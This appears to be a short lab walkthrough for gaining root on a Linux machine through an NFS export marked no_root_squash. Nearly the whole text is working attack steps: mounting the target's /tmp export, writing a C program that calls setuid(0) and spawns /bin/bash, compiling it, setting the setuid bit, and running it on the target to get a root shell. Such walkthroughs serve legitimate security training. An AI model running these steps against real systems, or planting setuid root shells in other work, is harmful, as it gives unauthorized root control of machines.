In command line type: cat /etc/exports
From the output, notice that “no_root_squash” option is defined for the “/tmp” export.


1. Open command prompt and type: showmount -e MACHINE_IP
2. In command prompt type: mkdir /tmp/1
3. In command prompt type: mount -o rw,vers=2 MACHINE_IP:/tmp /tmp/1
In command prompt type:
echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/1/x.c
4. In command prompt type: gcc /tmp/1/x.c -o /tmp/1/x
5. In command prompt type: chmod +s /tmp/1/x

Linux VM

1. In command prompt type: /tmp/x
2. In command prompt type: id

